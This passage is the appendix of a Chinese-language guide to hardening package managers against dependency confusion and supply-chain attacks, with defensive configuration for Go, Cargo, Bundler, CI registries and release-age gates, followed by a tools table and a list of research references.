### A.2.5 Go Modules

配置私有模块，使其不使用公共 proxy 与 checksum DB：

```bash
# Use corporate proxy first, then public proxy as fallback
export GOPROXY=https://goproxy.corp.example,https://proxy.golang.org
# Mark private paths to skip proxy and checksum db
export GOPRIVATE=*.corp.example.com,github.com/your-org/*
export GONOSUMDB=*.corp.example.com,github.com/your-org/*
```

### A.2.6 Rust（Cargo）

用已批准的内部镜像或 vendor 目录替换 crates.io，不允许任意公共回退。

`.cargo/config.toml`：

```toml
[source.crates-io]
replace-with = "corp-mirror"

[source.corp-mirror]
registry = "https://crates-mirror.corp.example/index"
```

发布时显式使用 `--registry`，并把凭据限定到目标 registry。

### A.2.7 Ruby（Bundler）

使用 source block，并禁用多源 Gemfile，使 gem 只来自预期仓库。

`Gemfile`：

```ruby
source "https://gems.corp.example"

source "https://rubygems.org" do
  gem "rails"
  gem "pg"
end

source "https://gems.corp.example" do
  gem "company-logging"
end
```

在配置层强制：

```bash
bundle config set disable_multisource true
```

### A.2.8 CI/CD 与 registry 控制

- 私有 registry 作为单一入口：
  - 使用 Artifactory / Nexus / CodeArtifact / GitHub Packages / Azure Artifacts 作为开发者与 CI 唯一可达的端点。
  - 实施 block/allow 规则，使内部命名空间永远不会从上游公共源解析。
- CI 中的 lockfile 不可变：
  - npm：提交 `package-lock.json`，使用 `npm ci`。
  - Yarn：提交 `yarn.lock`，使用 `yarn install --immutable`。
  - Python：提交带 hash 的 `requirements.txt`，强制 `--require-hashes`。
  - Gradle：提交 `verification-metadata.xml`，对未知工件失败。
- 出站控制：阻断 CI 直连公共 registry，只允许经批准的代理。
- 名称预留：在支持的公共仓库预注册内部名/命名空间。
- 包来源证明 / attestation：发布公共包时启用 provenance/attestations，使下游更容易发现篡改。<sup>[7]</sup>

### A.2.9 冷却期 / 新版本年龄门控

新的恶意版本常被快速检测并下架。延迟采用新发布的版本可以挡住一大类机会型供应链入侵：<sup>[8][12][13]</sup>

```yaml
# pnpm-workspace.yaml
minimumReleaseAge: 10080 # 7 days in minutes
```

```yaml
# .yarnrc.yml
npmMinimalAgeGate: "7d"
```

```toml
# bunfig.toml
[install]
minimumReleaseAge = 604800 # 7 days in seconds
```

```ini
# .npmrc
min-release-age=7
```

这些控制**不能**替代 lockfile 或 trusted publishing，但它们减少了对几分钟或几小时前刚发布的包的暴露。

### A.2.10 案例：AWS CodeArtifact

该漏洞发现于 AWS CodeArtifact（细节见 <sup>[2]</sup>）。AWS 增加了控制项，把依赖/feed 标记为 internal 或 external，使客户端不会把“internal”名称从上游公共仓库拉取。<sup>[2]</sup>

## A.3 工具

| 工具 | 用途 | 对应章节 |
|---|---|---|
| npm / Yarn / pnpm / npx | registry 与 scope 配置、immutable install、npx 解析行为 | 0x03、0x08、A.2.1 |
| pip / pip-tools | 索引选择、`--require-hashes`、`pip-compile --generate-hashes` | A.2.2 |
| NuGet + Package Source Mapping | 把包 ID 模式绑定到显式 feed | A.2.3 |
| Maven Enforcer / Gradle dependency verification | 禁止 POM 仓库、校验依赖工件 | A.2.4 |
| Go 工具链 | `GOPROXY` / `GOPRIVATE` / `GONOSUMDB` | A.2.5 |
| Cargo | source replacement / `--registry` | A.2.6 |
| Bundler | source block / `disable_multisource` | A.2.7 |
| `unzip` | 以 ZIP 方式检查 wheel 的 `.data/purelib` 与 `RECORD` | 0x07 |
| 私有 registry / 代理（Artifactory、Nexus、CodeArtifact、GitHub Packages、Azure Artifacts） | 单一入口、内部命名空间 block/allow | A.2.8 |

## 参考资料

- [1] [Dependency Confusion: How I Hacked Into Apple, Microsoft and Dozens of Other Companies](https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610)
- [2] [Dependency confusion in AWS CodeArtifact](https://zego.engineering/dependency-confusion-in-aws-codeartifact-86b9ff68963d)
- [3] [NuGet Package Source Mapping - Microsoft Learn](https://learn.microsoft.com/en-us/nuget/consume-packages/package-source-mapping)
- [4] [Yarn - .yarnrc.yml configuration reference](https://yarnpkg.com/configuration/yarnrc/)
- [5] [Frequently Asked Questions About the Axios npm Supply Chain Attack by North Korea-Nexus Threat Actor UNC1069 - Tenable](https://www.tenable.com/blog/faq-about-the-axios-npm-supply-chain-attack-by-north-korea-nexus-threat-actor-unc1069)
- [6] [About trusted publishers - npm Docs](https://docs.npmjs.com/trusted-publishers/)
- [7] [Generating provenance statements - npm Docs](https://docs.npmjs.com/generating-provenance-statements)
- [8] [npm CLI v11 changelog](https://docs.npmjs.com/cli/v11/using-npm/changelog/)
- [9] [npm exec command reference - npm Docs](https://docs.npmjs.com/cli/v11/commands/npm-exec/)
- [10] [npx Used Confusion and It's Super Effective](https://www.landh.tech/blog/20260521-npx-used-confusion-and-its-super-effective)
- [11] [npx Confusion: Packages That Forgot to Claim Their Own Name](https://www.aikido.dev/blog/npx-confusion-unclaimed-package-names)
- [12] [pnpm Settings reference (minimumReleaseAge)](https://pnpm.io/settings)
- [13] [Bun bunfig.toml runtime configuration reference](https://bun.sh/docs/runtime/bunfig)
- [14] [OpenCode security advisory GHSA-632h-h47v-g4x4](https://github.com/anomalyco/opencode/security/advisories/GHSA-632h-h47v-g4x4)
- [15] [Datadog Security Labs - OpenCode upgrade remote code execution](https://securitylabs.datadoghq.com/articles/opencode-upgrade-remote-code-execution/)
- [16] [npm package specification](https://docs.npmjs.com/cli/v12/using-npm/package-spec)
- [17] [RubyHack – RubyGems and RubyDoc investigation](https://www.rubyhack.ai/)
- [18] [JFrog Security Research – GemStuffer analysis](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [19] [YARD Getting Started – `.yardopts` options file](https://www.rubydoc.info/gems/yard/file/docs/GettingStarted.md)
- [20] [YARD::CLI::Command – `--load` and safe mode](https://www.rubydoc.info/gems/yard/YARD/CLI/Command)
- [21] [JFrog Security Research - LiteLLM Hijacked Again: Malicious 1.107.0 Wheels](https://research.jfrog.com/post/litellm-hijacked-again/)
- [22] [Maturin User Guide - Configuration](https://www.maturin.rs/config.html)
- [23] [Python Packaging User Guide - Wheel distribution format](https://packaging.python.org/en/latest/specifications/binary-distribution-format/)
- [24] [Python documentation - `site` module](https://docs.python.org/3/library/site.html)
- [25] [JFrog Security Research - Contagious Interview - One Interview Away From Infection](https://research.jfrog.com/post/accurasofthire-fake-interview)